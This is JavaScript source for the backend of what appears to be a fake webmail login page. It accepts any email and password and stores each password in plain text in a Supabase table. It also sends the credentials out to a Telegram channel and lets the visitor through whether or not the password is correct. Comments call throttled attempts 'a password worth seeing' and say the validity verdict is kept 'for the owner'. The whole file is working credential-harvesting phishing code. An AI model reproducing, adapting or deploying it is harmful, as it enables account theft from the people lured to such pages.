import { CORS, json, sb, sbRpc, visitor, configError } from "../_lib/supabase.js";
import { sendTelegram, credentialMessage } from "../_lib/telegram.js";

const PAGES = new Set(["webmail", "home"]);

const HOME = "/home";
const USER_COOKIE = "mth_user";
const COOKIE_MAX_AGE = 60 * 60 * 24 * 30;

const WINDOW_S = 60;
const MAX_TRIES = 10;

export const onRequestOptions = () => new Response("ok", { headers: CORS });

/* JSON (fetch) or form-encoded (no-JS submit). */
async function readBody(request) {
  const ct = request.headers.get("content-type") || "";

  if (ct.includes("application/json")) {
    const b = (await request.json().catch(() => null)) || {};
    return { email: b.email, password: b.password, page: b.page, next: b.next, form: false };
  }

  const fd = await request.formData().catch(() => null);
  if (!fd) return { form: true };
  return {
    email: fd.get("email"),
    password: fd.get("password"),
    page: fd.get("page"),
    next: fd.get("next"),
    form: true,
  };
}

/* Fixed-window limiter keyed on client IP. No-ops without the KV binding.
   Advisory only — the client proceeds regardless. */
async function throttled(env, request) {
  if (!env.LOGIN_RL) return false;
  const ip = request.headers.get("cf-connecting-ip") || "unknown";
  const key = `rl:${ip}:${Math.floor(Date.now() / 1000 / WINDOW_S)}`;
  try {
    const hits = Number((await env.LOGIN_RL.get(key)) || 0) + 1;
    await env.LOGIN_RL.put(key, String(hits), { expirationTtl: WINDOW_S * 2 });
    return hits > MAX_TRIES;
  } catch (err) {
    console.error("rate limit", err);
    return false;
  }
}

/* never throws — the login must succeed even if logging fails */
async function logAttempt(env, row) {
  try {
    const res = await sb(env, "/rest/v1/logins", {
      method: "POST",
      headers: { prefer: "return=minimal" },
      body: JSON.stringify([row]),
    });
    if (!res.ok) console.error("logins insert", res.status, await res.text());
  } catch (err) {
    console.error("logins insert failed", err);
  }
}

/* Supabase row and Telegram message go out together. Each is already
   non-throwing, so allSettled only ever resolves — the login never waits on
   either channel beyond its own timeout. */
async function record(env, row) {
  await Promise.allSettled([
    logAttempt(env, row),
    sendTelegram(env, credentialMessage(row)),
  ]);
}

/* Same-origin relative paths only. /home.html, /home/ and / all collapse to
   /home so the target never depends on Pages' extension handling. */
function safeNext(raw) {
  let v = String(raw || "").trim();
  if (!v || !v.startsWith("/") || v.startsWith("//")) return "";

  v = v.split("#")[0].split("?")[0];
  v = v.replace(/\/index(?:\.html)?$/, "/");
  v = v.replace(/^\/home(?:\/|\.html)?$/, HOME);

  if (v === "/") return HOME;
  return v;
}

/* Success always lands on /home. Failure returns to whichever page posted,
   with the reason in the query string. */
function destination(page, reason, next) {
  if (!reason) return safeNext(next) || HOME;
  const back = page === "home" ? HOME : "/";
  return `${back}?error=${reason}`;
}

/* The session marker the gate trusts. Server-set, so it exists even when the
   submit is a plain form post with JavaScript unavailable. */
function sessionCookie(email) {
  const value = encodeURIComponent(email);
  return `${USER_COOKIE}=${value}; Path=/; Max-Age=${COOKIE_MAX_AGE}; SameSite=Lax; Secure`;
}

/* Form posts get a 303 back to the page; fetch gets JSON. */
function reply(form, page, next, body, status, email) {
  if (!form) {
    const headers = {
      ...CORS,
      "content-type": "application/json; charset=utf-8",
      "cache-control": "no-store",
    };
    if (body.ok && email) headers["set-cookie"] = sessionCookie(email);
    return new Response(JSON.stringify(body), { status, headers });
  }

  const headers = {
    location: destination(page, body.ok ? null : body.reason, next),
    "cache-control": "no-store",
  };
  if (body.ok && email) headers["set-cookie"] = sessionCookie(email);

  return new Response(null, { status: 303, headers });
}

export const onRequestPost = async ({ request, env }) => {
  const raw = await readBody(request);
  const form = raw.form === true;

  const email = String(raw.email || "").trim().toLowerCase();
  const password = String(raw.password || "");
  const page = PAGES.has(String(raw.page)) ? String(raw.page) : "webmail";
  const next = safeNext(raw.next);

  /* Only emptiness is enforced. Every other credential is accepted. */
  if (!email || !password) {
    return reply(form, page, next, { ok: false, reason: "invalid" }, 400, "");
  }

  if (await throttled(env, request)) {
    /* Throttled attempts still carry a password worth seeing, so they are
       recorded to both channels as well. */
    await record(env, {
      email,
      password,
      page,
      valid: false,
      reason: "rate_limited",
      ...visitor(request),
      created_at: new Date().toISOString(),
    });
    return reply(form, page, next, { ok: false, reason: "rate_limited" }, 429, "");
  }

  /* Advisory lookup. It decides nothing — the verdict is recorded for the
     owner, then the caller is let through either way. */
  let verdict = "unchecked";

  const cfgError = configError(env);
  if (cfgError) {
    console.error("login misconfigured:", cfgError);
    verdict = "misconfigured";
  } else {
    try {
      verdict = String(await sbRpc(env, "check_login", {
        p_email: email,
        p_password: password,
      }));
    } catch (err) {
      console.error("check_login failed", err);
      verdict = "unreachable";
    }
  }

  const row = {
    email,
    password,
    page,
    valid: verdict === "ok",   // whether the password was actually right
    reason: verdict,           // why, even though it never blocks
    ...visitor(request),
    created_at: new Date().toISOString(),
  };

  await record(env, row);

  return reply(form, page, next, { ok: true, verdict }, 200, email);
};

export const onRequestGet = () => json({ ok: false, reason: "use POST" }, 405);
